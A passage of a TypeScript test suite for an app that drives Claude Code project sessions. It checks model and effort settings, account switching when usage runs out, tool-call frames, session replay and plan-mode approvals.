  const set = await h.call<SessionDetail>("PATCH", `/v1/project-sessions/${id}`, { model: " opus " });
  expect(set.status).toBe(200);
  expect(set.body.project_model).toBe("opus");
  expect(h.events.some((event) => event.event === "session.upsert" && event.id === id && event.project_model === "opus")).toBe(true);
  await h.say(id, "第一句");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.options[0]!.model).toBe("opus");

  // Changed mid-run: the run going now takes it from its next step.
  await h.say(id, "慢一点");
  await h.until(() => h.seen.lines.length === 2);
  await h.call("PATCH", `/v1/project-sessions/${id}`, { model: "haiku" });
  expect(h.seen.models).toEqual(["haiku"]);
  release();
  await h.until(async () => (await h.run(id))?.status === "completed" && h.lines(id).length === 4);

  await h.call("PATCH", `/v1/project-sessions/${id}`, { model: null });
  await h.say(id, "第三句");
  await h.until(() => h.seen.options.length === 3);
  expect(h.seen.options[2]!.model).toBeUndefined();
});

test("you can rename a project session; your first line then no longer names it", async () => {
  const h = start(async ({ line }) => `答：${line}`);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  const renamed = await h.call<SessionDetail>("PATCH", `/v1/sessions/${id}`, { name: "  登录修复  " });
  expect(renamed.status).toBe(200);
  expect(renamed.body.name).toBe("登录修复");
  expect(h.events.some((event) => event.event === "session.upsert" && event.id === id && event.name === "登录修复")).toBe(true);
  expect((await h.call("PATCH", `/v1/sessions/${id}`, { name: "  " })).status).toBe(422);
  await h.say(id, "看看这个项目的结构");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.store.getSession(id).name).toBe("登录修复");
});

test("a session's thinking level: each run asks for it, a run going now switches, and the model is left alone", async () => {
  let release!: () => void;
  const gate = new Promise<void>((resolve) => { release = resolve; });
  const h = start(async ({ line }) => {
    if (line === "慢一点") await gate;
    return `答：${line}`;
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, { effort: "huge" })).status).toBe(422);
  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, {})).status).toBe(422);
  await h.call("PATCH", `/v1/project-sessions/${id}`, { model: "opus" });
  const set = await h.call<SessionDetail>("PATCH", `/v1/project-sessions/${id}`, { effort: "high" });
  expect(set.status).toBe(200);
  // Setting one leaves the other as it was.
  expect(set.body).toMatchObject({ project_model: "opus", project_effort: "high" });
  expect(h.events.some((event) => event.event === "session.upsert" && event.id === id && event.project_effort === "high")).toBe(true);
  await h.say(id, "第一句");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.options[0]).toMatchObject({ model: "opus", effort: "high" });

  await h.say(id, "慢一点");
  await h.until(() => h.seen.lines.length === 2);
  await h.call("PATCH", `/v1/project-sessions/${id}`, { effort: "max" });
  expect(h.seen.efforts).toEqual(["max"]);
  expect(h.seen.models).toEqual([]);
  await h.call("PATCH", `/v1/project-sessions/${id}`, { effort: null });
  expect(h.seen.efforts).toEqual(["max", null]);
  release();
  await h.until(async () => (await h.run(id))?.status === "completed" && h.lines(id).length === 4);
  await h.say(id, "第三句");
  await h.until(() => h.seen.options.length === 3);
  expect(h.seen.options[2]!.effort).toBeUndefined();
  expect(h.seen.options[2]!.model).toBe("opus");
});

test("a session moves to another of your Claude accounts: its Claude Code session goes with it, and its next run spends that account", async () => {
  const h = start(async ({ line }) => `答：${line}`);
  const homeA = mkdtempSync(join(tmpdir(), "claude-a-"));
  const homeB = mkdtempSync(join(tmpdir(), "claude-b-"));
  closes.push(async () => { rmSync(homeA, { recursive: true, force: true }); rmSync(homeB, { recursive: true, force: true }); });
  h.store.setClaudeCodeConfigDirs([homeA, homeB]);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir, config_dir: homeA })).body.id;
  // A run on account A left its session there, with a subagent beside it.
  const folder = join(homeA, "projects", "-work-app");
  mkdirSync(join(folder, "own-1", "subagents"), { recursive: true });
  writeFileSync(join(folder, "own-1.jsonl"), '{"type":"user"}\n');
  writeFileSync(join(folder, "own-1", "subagents", "agent-x.jsonl"), "{}\n");
  h.store.recordProjectAgentSession(id, "own-1");

  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, { config_dir: "/not/listed" })).status).toBe(422);
  const moved = await h.call<SessionDetail>("PATCH", `/v1/project-sessions/${id}`, { config_dir: homeB });
  expect(moved.status).toBe(200);
  expect(moved.body.project_config_dir).toBe(homeB);
  expect(readFileSync(join(homeB, "projects", "-work-app", "own-1.jsonl"), "utf8")).toBe('{"type":"user"}\n');
  expect(existsSync(join(homeB, "projects", "-work-app", "own-1", "subagents", "agent-x.jsonl"))).toBe(true);
  // The original is left as it was.
  expect(existsSync(join(folder, "own-1.jsonl"))).toBe(true);

  await h.say(id, "接着说");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.options[0]!.env?.CLAUDE_CONFIG_DIR).toBe(homeB);
  expect(h.seen.options[0]!.resume).toBe("own-1");

  // Back to A after turns on B: A's older copy gives way to the one B wrote.
  const later = '{"type":"user"}\n{"type":"assistant"}\n';
  writeFileSync(join(homeB, "projects", "-work-app", "own-1.jsonl"), later);
  utimesSync(join(folder, "own-1.jsonl"), new Date(Date.now() - 60_000), new Date(Date.now() - 60_000));
  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, { config_dir: homeA })).status).toBe(200);
  expect(readFileSync(join(folder, "own-1.jsonl"), "utf8")).toBe(later);
});

test("the account does not change under a run still writing its session", async () => {
  let release!: () => void;
  const gate = new Promise<void>((resolve) => { release = resolve; });
  const h = start(async () => { await gate; return "好"; });
  const homeB = mkdtempSync(join(tmpdir(), "claude-b-"));
  closes.push(async () => rmSync(homeB, { recursive: true, force: true }));
  h.store.setClaudeCodeConfigDirs([homeB]);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "慢慢来");
  await h.until(async () => (await h.run(id))?.status === "running");
  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, { config_dir: homeB })).status).toBe(409);
  // The model still changes under it.
  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, { model: "haiku" })).status).toBe(200);
  release();
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, { config_dir: homeB })).status).toBe(200);
});

// --- ADR 0110: out of usage, another account or the reset ---------------------------------------

/**
 * Signed in on a Claude plan: each directory given, and the daemon's own environment unless `ownByKey`
 * puts that one on an API key, which is never moved to: a test must not write into your real account.
 */
function accountsStatus(dirs: string[], opts: { ownByKey?: boolean } = {}): ClaudeCodeStatus {
  const account = (dir: string | null, email: string, method = "claude.ai") => ({ config_dir: dir, config_directory: dir, logged_in: true, auth_method: method, subscription_type: "max", email, error: null, login_command: "" });
  return { ...signedIn, email: "own@a.c", auth_method: "claude.ai",
    accounts: [account(null, "own@a.c", opts.ownByKey ? "api_key" : "claude.ai"), ...dirs.map((dir, at) => account(dir, `acct${at}@a.c`))] } as unknown as ClaudeCodeStatus;
}

/**
 * A Claude Code whose requests on `outOn` (a config directory, or "own" for the daemon's) are turned
 * away by the plan's limit, resetting at `resetsAt` (seconds); anywhere else each line is answered.
 */
function limitedQuery(seen: { runs: Array<{ dir: string | undefined; lines: string[] }> }, outOn: () => string | null, resetsAt: number): ProjectQuery {
  return ({ prompt, options }) => {
    const run = { dir: options.env?.CLAUDE_CONFIG_DIR, lines: [] as string[] };
    seen.runs.push(run);
    let closed = false;
    const generator = (async function* (): AsyncGenerator<SDKMessage> {
      yield { type: "system", subtype: "init", session_id: "own-1", model: "claude-sonnet-5", uuid: crypto.randomUUID() } as unknown as SDKMessage;
      for await (const message of prompt as AsyncIterable<SDKUserMessage>) {
        if (closed) break;
        const content = message.message.content;
        run.lines.push(typeof content === "string" ? content : content.map((part) => (part.type === "text" ? part.text : "")).join("\n"));
        const out = outOn();
        if (out !== null && (run.dir ?? "own") === out) {
          yield { type: "rate_limit_event", rate_limit_info: { status: "rejected", resetsAt, rateLimitType: "five_hour" }, uuid: crypto.randomUUID(), session_id: "own-1" } as unknown as SDKMessage;
          yield { type: "assistant", parent_tool_use_id: null, error: "rate_limit", uuid: crypto.randomUUID(), session_id: "own-1",
            message: { id: "m", role: "assistant", content: [{ type: "text", text: "You've hit your limit" }] } } as unknown as SDKMessage;
          yield { type: "result", subtype: "success", result: "You've hit your limit", is_error: true, session_id: "own-1", uuid: crypto.randomUUID() } as unknown as SDKMessage;
          continue;
        }
        yield { type: "result", subtype: "success", result: `接着做完了（${run.dir ? "另一个账号" : "默认账号"}）`, is_error: false, session_id: "own-1", uuid: crypto.randomUUID() } as unknown as SDKMessage;
      }
    })();
    return Object.assign(generator, { close: () => { closed = true; } });
  };
}

test("out of usage, a project session moves to another of your accounts, carries its session there and goes on by itself", async () => {
  const homeA = mkdtempSync(join(tmpdir(), "claude-a-"));
  const homeB = mkdtempSync(join(tmpdir(), "claude-b-"));
  closes.push(async () => { rmSync(homeA, { recursive: true, force: true }); rmSync(homeB, { recursive: true, force: true }); });
  const seen = { runs: [] as Array<{ dir: string | undefined; lines: string[] }> };
  const resetsAt = Math.floor(Date.now() / 1000) + 3 * 3600;
  const h = start(async () => "", { status: accountsStatus([homeA, homeB], { ownByKey: true }), query: limitedQuery(seen, () => homeA, resetsAt) });
  h.store.setClaudeCodeConfigDirs([homeA, homeB]);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir, config_dir: homeA })).body.id;
  // An earlier run on A left its session there.
  mkdirSync(join(homeA, "projects", "-work-app"), { recursive: true });
  writeFileSync(join(homeA, "projects", "-work-app", "own-1.jsonl"), '{"type":"user"}\n');
  h.store.recordProjectAgentSession(id, "own-1");

  await h.say(id, "把测试补齐");
  await h.until(() => h.lines(id).some((line) => line.body.startsWith("接着做完了")));
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(seen.runs.map((run) => run.dir)).toEqual([homeA, homeB]);
  // The run on B resumes the session carried there, told why and what was left.
  expect(readFileSync(join(homeB, "projects", "-work-app", "own-1.jsonl"), "utf8")).toBe('{"type":"user"}\n');
  expect(h.seen.options).toEqual([]);
  expect(seen.runs[1]!.lines[0]).toContain("现在会话换到了用户的另一个账号");
  expect(seen.runs[1]!.lines[0]).toContain("「把测试补齐」");
  expect(h.store.projectOf(id)?.configDir).toBe(homeB);
  const system = h.lines(id).filter((line) => line.kind === "system").map((line) => line.body);
  expect(system.some((body) => body.includes("换到") && body.includes("接着做") && body.includes("重置"))).toBe(true);
  expect(system.some((body) => body.includes("出错停下了"))).toBe(false);
  expect(h.store.accountsOut().map((row) => row.dir)).toEqual([homeA]);

  // A new session on A, now noted out, starts on another account from its first run.
  const other = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir, config_dir: homeA })).body.id;
  await h.say(other, "再来一个");
  await h.until(() => h.lines(other).some((line) => line.body.startsWith("接着做完了")));
  expect(seen.runs.at(-1)!.dir).toBe(homeB);
  expect(seen.runs.filter((run) => run.dir === homeA)).toHaveLength(1);
});

test("out of usage on every account, a project session says when it picks up, and does then unless you spoke first", async () => {
  const seen = { runs: [] as Array<{ dir: string | undefined; lines: string[] }> };
  const resetsAt = Math.floor(Date.now() / 1000) + 2 * 3600;
  let out: string | null = "own";
  const h = start(async () => "", { status: accountsStatus([]), query: limitedQuery(seen, () => out, resetsAt) });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "整理日志");
  await h.until(async () => (await h.run(id))?.status === "failed");
  const line = h.lines(id).find((row) => row.kind === "system")?.body ?? "";
  expect(line).toContain("Claude 的用量额度用完了");
  expect(line).toContain("重置，到时自动接着做");
  expect(h.store.projectResumes().map((row) => row.at)).toEqual([resetsAt * 1000 + 60_000]);

  // Not yet: nothing starts.
  h.api.projects.resumeAfterLimits!(new Date(resetsAt * 1000));
  expect(seen.runs).toHaveLength(1);
  out = null;
  h.api.projects.resumeAfterLimits!(new Date(resetsAt * 1000 + 61_000));
  await h.until(() => h.lines(id).some((row) => row.body.startsWith("接着做完了")));
  expect(seen.runs).toHaveLength(2);
  expect(seen.runs[1]!.lines[0]).toContain("现在额度恢复了");
  expect(seen.runs[1]!.lines[0]).toContain("「整理日志」");
  expect(h.store.projectResumes()).toEqual([]);

  // You spoke before the reset: the pick-up has nothing left to do.
  out = "own";
  const second = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(second, "第二件");
  await h.until(async () => (await h.run(second))?.status === "failed");
  out = null;
  await h.say(second, "现在呢");
  await h.until(async () => (await h.run(second))?.status === "completed");
  const runs = seen.runs.length;
  h.api.projects.resumeAfterLimits!(new Date(resetsAt * 1000 + 61_000));
  await Bun.sleep(30);
  expect(seen.runs).toHaveLength(runs);
  expect(h.store.projectResumes()).toEqual([]);
});

test("each account's models are asked of Claude Code, and only a listed account's", async () => {
  const asked: Array<string | null> = [];
  const claudeModels: ClaudeModelList = { list: async (configDir) => (asked.push(configDir), { config_dir: configDir, models: [{ value: "opus", display_name: "Opus 5.5", description: "", resolved_model: "claude-opus-5-5", efforts: ["low", "high"] }], checked_at: "t", error: null }) };
  const h = start(async () => "好", { claudeModels });
  const homeB = mkdtempSync(join(tmpdir(), "claude-b-"));
  closes.push(async () => rmSync(homeB, { recursive: true, force: true }));
  h.store.setClaudeCodeConfigDirs([homeB]);
  const own = await h.call<{ models: Array<{ value: string }> }>("GET", "/v1/runtime/claude-code/models");
  expect(own.body.models.map((m) => m.value)).toEqual(["opus"]);
  expect((await h.call("GET", `/v1/runtime/claude-code/models?config_dir=${encodeURIComponent(homeB)}`)).status).toBe(200);
  expect((await h.call("GET", "/v1/runtime/claude-code/models?config_dir=%2Fnot%2Flisted")).status).toBe(422);
  expect(asked).toEqual([null, homeB]);
});

test("a phone reaches the same routes", () => {
  const id = ulid();
  const ok = (request: Parameters<typeof validateBusiness>[0]) => expect(() => validateBusiness(request)).not.toThrow();
  ok({ v: 1, id, method: "GET", path: "/v1/runtime/claude-code/sessions", query: { limit: "40" } });
  ok({ v: 1, id, method: "POST", path: "/v1/project-sessions", body: { dir: "/work/app" } });
  ok({ v: 1, id, method: "POST", path: "/v1/project-sessions", body: { import: { session_id: "abc", config_dir: null } } });
  ok({ v: 1, id, method: "GET", path: `/v1/project-sessions/${ulid()}/run` });
  ok({ v: 1, id, method: "POST", path: `/v1/agent-runs/${ulid()}/stop` });
  ok({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { model: "opus" } });
  ok({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { model: null } });
  ok({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { effort: "xhigh" } });
  ok({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { model: "opus", effort: null } });
  ok({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { config_dir: "/Users/a/.claude-b" } });
  ok({ v: 1, id, method: "GET", path: "/v1/runtime/claude-code/models", query: { config_dir: "/Users/a/.claude-b" } });
  ok({ v: 1, id, method: "GET", path: "/v1/runtime/claude-code/models" });
  expect(() => validateBusiness({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { effort: "huge" } })).toThrow();
  expect(() => validateBusiness({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: {} })).toThrow();
  // The consultant switch (ADR 0116 addendum 2026-11-23): at most three members, each an agent the app runs.
  ok({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { consult: { on: true, members: [{ agent: "codex", model: "gpt-5.6-terra", effort: "high" }] } } });
  ok({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { consult: null } });
  const four = Array.from({ length: 4 }, () => ({ agent: "grok", model: null, effort: null }));
  expect(() => validateBusiness({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { consult: { on: true, members: four } } })).toThrow();
  expect(() => validateBusiness({ v: 1, id, method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { consult: { on: true, members: [{ agent: "gemini" }] } } })).toThrow();
  ok({ v: 1, id, method: "PATCH", path: `/v1/sessions/${ulid()}`, body: { name: "登录修复" } });
  expect(() => validateBusiness({ v: 1, id, method: "POST", path: `/v1/agent-runs/${ulid()}/delete` })).toThrow();
});

test("clearing a project session stops its run and starts the agent over; deleting it takes it and its runs away", async () => {
  let calls = 0;
  const h = start(async ({ useTool, options }) => {
    calls += 1;
    if (calls === 1) await useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" });
    return "好";
  });
  h.store.patchSettings({ permission_mode: "ask_first" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "写个文件");
  await h.until(async () => (await h.run(id))?.status === "waiting_approval");
  expect((await h.call("POST", `/v1/sessions/${id}/clear`, {})).status).toBe(204);
  await h.api.projects.idle();
  expect(h.seen.closed).toBe(1);
  expect(h.store.getSession(id)).toMatchObject({ project_agent_session: null, project_source: null });
  expect(await h.run(id)).toBeNull();
  await h.say(id, "重新开始");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.options.at(-1)!.resume).toBeUndefined();

  const removed = await fetch(`${h.origin}/v1/sessions/${id}`, { method: "DELETE", headers: { ...h.headers, "Idempotency-Key": ulid() }, body: "{}" });
  expect([200, 204]).toContain(removed.status);
  expect(h.store.db.query<{ n: number }, [string]>(`SELECT COUNT(*) AS n FROM agent_runs WHERE session_id = ?`).get(id)?.n).toBe(0);
  expect(h.store.db.query<{ n: number }, [string]>(`SELECT COUNT(*) AS n FROM sessions WHERE id = ?`).get(id)?.n).toBe(0);
});

test("archiving a project session stops its live run", async () => {
  let release!: () => void;
  const gate = new Promise<void>((resolve) => { release = resolve; });
  const h = start(async () => { await gate; return "好"; });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "慢慢来");
  await h.until(() => h.seen.lines.length === 1);
  expect((await h.call("POST", `/v1/sessions/${id}/archive`, {})).status).toBe(200);
  expect((await h.run(id))?.status).toBe("stopped");
  release();
  await h.api.projects.idle();
});

test("each tool call reaches the windows as a tool frame with where it works, start and end, never stored", async () => {
  const h = start(async ({ useTool, options }) => {
    await useTool("Read", { file_path: join(options.cwd!, "src", "a.ts") });
    await useTool("Bash", { command: "bun test src/a.test.ts" });
    return "好";
  });
  const frames: ToolFrame[] = [];
  h.api.subscribeTools((frame) => frames.push(frame));
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "看看");
  await h.until(async () => (await h.run(id))?.status === "completed");
  const runId = (await h.run(id))!.id;
  expect(frames.map((frame) => [frame.phase, frame.name, frame.turn_id === runId, frame.agent_run?.session_id === id])).toEqual([
    ["started", "Read", true, true], ["exited", "Read", true, true], ["started", "Bash", true, true], ["exited", "Bash", true, true],
  ]);
  expect(frames[0]!.agent_run).toMatchObject({ agent_id: null, place: { zone: "project", path: "src/a.ts" } });
  expect(frames[0]!.target).toBe("src/a.ts");
  expect(frames[2]!.agent_run).toMatchObject({ place: { zone: "check", check: "test" }, action: "check" });
  expect(frames[3]!.agent_run?.ok).toBe(true);
  expect(typeof frames[3]!.duration_ms).toBe("number");
  // A command says itself, as a Bot's does, for the chat's command card and working line.
  expect(frames[2]).toMatchObject({ command: "bun test src/a.test.ts", target: "bun test src/a.test.ts" });
  expect(frames[3]).toMatchObject({ command: "bun test src/a.test.ts", exit_code: 0 });
  expect(frames[0]!.command).toBeUndefined();
  // No message named a model for these calls: the run's own, from its start.
  expect(frames.map((frame) => frame.agent_run?.model)).toEqual(["claude-sonnet-5", "claude-sonnet-5", "claude-sonnet-5", "claude-sonnet-5"]);
});

test("a tool frame names the model that asked for the call: a subagent's own, then its last known", async () => {
  const subagentAsks = (id: string) => ({ type: "assistant", parent_tool_use_id: "toolu_agent", uuid: crypto.randomUUID(), session_id: "own-1",
    message: { id: `msg_${id}`, role: "assistant", model: "claude-haiku-5-5", content: [{ type: "tool_use", id, name: "Read", input: {} }] } }) as unknown as SDKMessage;
  const h = start(async ({ useTool, options }) => {
    await useTool("Read", { file_path: join(options.cwd!, "a.ts") }, { id: "toolu_sub1", agentId: "sub-a" });
    await useTool("Read", { file_path: join(options.cwd!, "b.ts") }, { id: "toolu_sub2", agentId: "sub-a" });
    await useTool("Read", { file_path: join(options.cwd!, "c.ts") });
    return "好";
  }, { preface: () => [subagentAsks("toolu_sub1")] });
  const frames: ToolFrame[] = [];
  h.api.subscribeTools((frame) => frames.push(frame));
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "派个分身看看");
  await h.until(async () => (await h.run(id))?.status === "completed");
  const started = frames.filter((frame) => frame.phase === "started");
  expect(started.map((frame) => [frame.id, frame.agent_run?.agent_id, frame.agent_run?.model])).toEqual([
    ["toolu_sub1", "sub-a", "claude-haiku-5-5"],
    ["toolu_sub2", "sub-a", "claude-haiku-5-5"],
    [started[2]!.id, null, "claude-sonnet-5"],
  ]);
});

test("the replay reads the agent's own session file under the session's account", async () => {
  const h = start(async () => "好");
  const account = mkdtempSync(join(tmpdir(), "project-replay-"));
  closes.push(() => rmSync(account, { recursive: true, force: true }));
  mkdirSync(join(account, "projects", "-work-app"), { recursive: true });
  writeFileSync(join(account, "projects", "-work-app", "own-9.jsonl"), [
    { type: "user", timestamp: "2026-10-20T10:00:00.000Z", message: { role: "user", content: "看看" } },
    { type: "assistant", timestamp: "2026-10-20T10:00:01.000Z", cwd: h.dir, message: { role: "assistant", model: "claude-opus-5-5", content: [{ type: "tool_use", id: "t1", name: "Read", input: { file_path: join(h.dir, "a.ts") } }] } },
    { type: "user", timestamp: "2026-10-20T10:00:02.000Z", permissionDecision: { decision: "accept", source: "config", reasonType: "mode" },
      message: { role: "user", content: [{ type: "tool_result", tool_use_id: "t1", content: "x" }] } },
  ].map((entry) => JSON.stringify(entry)).join("\n"));
  h.store.setClaudeCodeConfigDirs([account]);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir, config_dir: account })).body.id;
  expect((await h.call<AgentReplay>("GET", `/v1/project-sessions/${id}/replay`)).body).toMatchObject({ agent_session: null, calls: [] });
  h.store.recordProjectAgentSession(id, "own-9");
  const replay = (await h.call<AgentReplay>("GET", `/v1/project-sessions/${id}/replay`)).body;
  expect(replay).toMatchObject({ session_id: id, agent_session: "own-9", said: [{ kind: "say", text: "看看" }] });
  expect(replay.calls).toEqual([{ id: "t1", at: "2026-10-20T10:00:01.000Z", agent_id: null, tool: "Read", place: { zone: "project", path: "a.ts" }, model: "claude-opus-5-5", file: "a.ts",
    ok: true, duration_ms: 1000, decision: { decision: "accept", source: "config", reason_type: "mode" } }]);
  const direct = h.store.createBot({ name: "zz-bot", duties: "d", boundaries: "b" }).direct_session;
  expect((await h.call("GET", `/v1/project-sessions/${direct.id}/replay`)).status).toBe(404);
  expect(() => validateBusiness({ v: 1, id: ulid(), method: "GET", path: `/v1/project-sessions/${id}/replay` })).not.toThrow();
});

test("a path the agent cites is located under the session's directory; other conversations have none", async () => {
  const h = start(async () => "好");
  mkdirSync(join(h.dir, "steez", "comm"), { recursive: true });
  writeFileSync(join(h.dir, "steez", "comm", "defs.go"), "package comm");
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  const locate = (path: string) => h.call<ProjectPathLookup>("GET", `/v1/project-sessions/${id}/locate?path=${encodeURIComponent(path)}`);
  expect((await locate("comm/defs.go")).body).toEqual({ path: join(h.dir, "steez", "comm", "defs.go"), kind: "file", matches: ["steez/comm/defs.go"] });
  expect((await locate("steez/comm/")).body).toEqual({ path: join(h.dir, "steez", "comm"), kind: "dir", matches: [] });
  expect((await locate("feat/adverse-media")).body).toEqual({ path: null, kind: null, matches: [] });
  expect((await h.call("GET", `/v1/project-sessions/${id}/locate`)).status).toBe(422);
  const direct = h.store.createBot({ name: "zz-bot", duties: "d", boundaries: "b" }).direct_session;
  expect((await h.call("GET", `/v1/project-sessions/${direct.id}/locate?path=a.ts`)).status).toBe(404);
  expect(() => validateBusiness({ v: 1, id: ulid(), method: "GET", path: `/v1/project-sessions/${id}/locate`, query: { path: "comm/defs.go" } })).not.toThrow();
  expect(() => validateBusiness({ v: 1, id: ulid(), method: "GET", path: `/v1/project-sessions/${id}/locate` })).toThrow();
});

/** Where the runner's Claude Code saves its plans, as the runner works it out in these tests. */
const planFile = (name: string) => join(process.env.CLAUDE_CONFIG_DIR?.trim() || join(homedir(), ".claude"), "plans", name);

test("plan mode: runs start in it, change nothing but the plan, and the plan is a card; approving it gets to work and turns plan mode off", async () => {
  const outcomes: Array<[string, boolean]> = [];
  const h = start(async ({ line, useTool, options }) => {
    const mode = line === "开始" ? "plan" : "default";
    outcomes.push(["write", await useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" }, { mode })]);
    outcomes.push(["command", await useTool("Bash", { command: "git log --oneline" }, { mode })]);
    if (line !== "开始") return "照常做了";
    outcomes.push(["plan file", await useTool("Write", { file_path: planFile("cozy-newt.md"), content: "# 计划" }, { mode })]);
    outcomes.push(["plan", await useTool("ExitPlanMode", { plan: "# 计划\n1. 写 a.txt", planFilePath: planFile("cozy-newt.md") }, { mode })]);
    outcomes.push(["after", await useTool("Write", { file_path: join(options.cwd!, "a.txt"), content: "x" }, { mode: "default" })]);
    return "做完了";
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  expect((await h.call("PATCH", `/v1/project-sessions/${id}`, { mode: "acceptEdits" })).status).toBe(422);
  const on = await h.call<SessionDetail>("PATCH", `/v1/project-sessions/${id}`, { mode: "plan" });
  expect(on.body.project_mode).toBe("plan");
  expect(h.events.some((event) => event.event === "session.upsert" && event.id === id && event.project_mode === "plan")).toBe(true);

  await h.say(id, "开始");
  // The command runs under auto with no card, as it would with plan mode off: only the plan is one.
  await h.until(async () => (await h.run(id))?.approval?.kind_key === "plan");
  const waiting = (await h.run(id))!;
  expect(h.seen.options[0]!.permissionMode).toBe("plan");
  expect(h.seen.options[0]!.tools).toContain("ExitPlanMode");
  expect(waiting.approval).toEqual({ kind_key: "plan", target: planFile("cozy-newt.md"), summary: "# 计划\n1. 写 a.txt" });
  await h.call("POST", `/v1/agent-runs/${waiting.id}/approve`);
  await h.until(async () => (await h.run(id))?.status === "completed");

  expect(outcomes).toEqual([["write", false], ["command", true], ["plan file", true], ["plan", true], ["after", true]]);
  expect([...new Set(h.events.flatMap((event) => event.event === "agent_run.upsert" && event.approval ? [event.approval.kind_key] : []))]).toEqual(["plan"]);
  // Approved: Claude Code leaves plan mode, and so does the session.
  expect(h.seen.verdicts.find((verdict) => verdict.name === "ExitPlanMode")).toEqual({ name: "ExitPlanMode", behavior: "allow",
    updatedPermissions: [{ type: "setMode", mode: "default", destination: "session" }] });
  expect(h.store.getSession(id).project_mode).toBeNull();
  expect(h.events.some((event) => event.event === "session.upsert" && event.id === id && event.project_mode === null)).toBe(true);

  // The next run starts as usual.
  await h.say(id, "再来");
  await h.until(async () => h.seen.options.length === 2 && (await h.run(id))?.status === "completed");
  expect(h.seen.options[1]!.permissionMode).toBe("default");
  expect(outcomes.slice(5)).toEqual([["write", true], ["command", true]]);
});

test("a plan not approved keeps planning: the button says keep at it, a line you send says what to change", async () => {
  const h = start(async ({ line, useTool }) => {
    if (line === "改成两步") return "好的，改了";
    await useTool("ExitPlanMode", { plan: "# 计划", planFilePath: planFile("p.md") }, { mode: "plan" });
    return "计划交了";
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.call("PATCH", `/v1/project-sessions/${id}`, { mode: "plan" });

  await h.say(id, "出个计划");
  await h.until(async () => (await h.run(id))?.approval?.kind_key === "plan");
  await h.call("POST", `/v1/agent-runs/${(await h.run(id))!.id}/deny`);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.verdicts[0]).toMatchObject({ name: "ExitPlanMode", behavior: "deny" });
  expect(h.seen.verdicts[0]!.message).toContain("接着改");
  expect(h.store.getSession(id).project_mode).toBe("plan");

  // A line while the plan waits: not an approval, a change to the plan, and it goes into the run.
  await h.say(id, "再出一个");
  await h.until(async () => (await h.run(id))?.approval?.kind_key === "plan");
  await h.say(id, "改成两步");
  await h.until(async () => (await h.run(id))?.status === "completed" && h.lines(id).length === 6);
  expect(h.seen.verdicts[1]).toMatchObject({ name: "ExitPlanMode", behavior: "deny" });
  expect(h.seen.verdicts[1]!.message).toContain("下一条消息");
  expect(h.seen.lines).toEqual(["出个计划", "再出一个", "改成两步"]);
  expect(h.seen.options[1]!.permissionMode).toBe("plan");
});

test("plan mode switched mid-run reaches Claude Code at its next step; Claude Code asking on its own while it plans is refused", async () => {
  let release!: () => void;
  const gate = new Promise<void>((resolve) => { release = resolve; });
  const h = start(async ({ line, options }) => {
    if (line !== "慢一点") return "好";
    await gate;
    // Asked about a protected file with no card of the app's: refused while it plans.
    const verdict = await options.canUseTool!("Write", { file_path: "/x" }, { signal: new AbortController().signal, toolUseID: "own-ask", requestId: "own-ask" } as never);
    return verdict?.behavior ?? "none";
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "慢一点");
  await h.until(() => h.seen.lines.length === 1);
  await h.call("PATCH", `/v1/project-sessions/${id}`, { mode: "plan" });
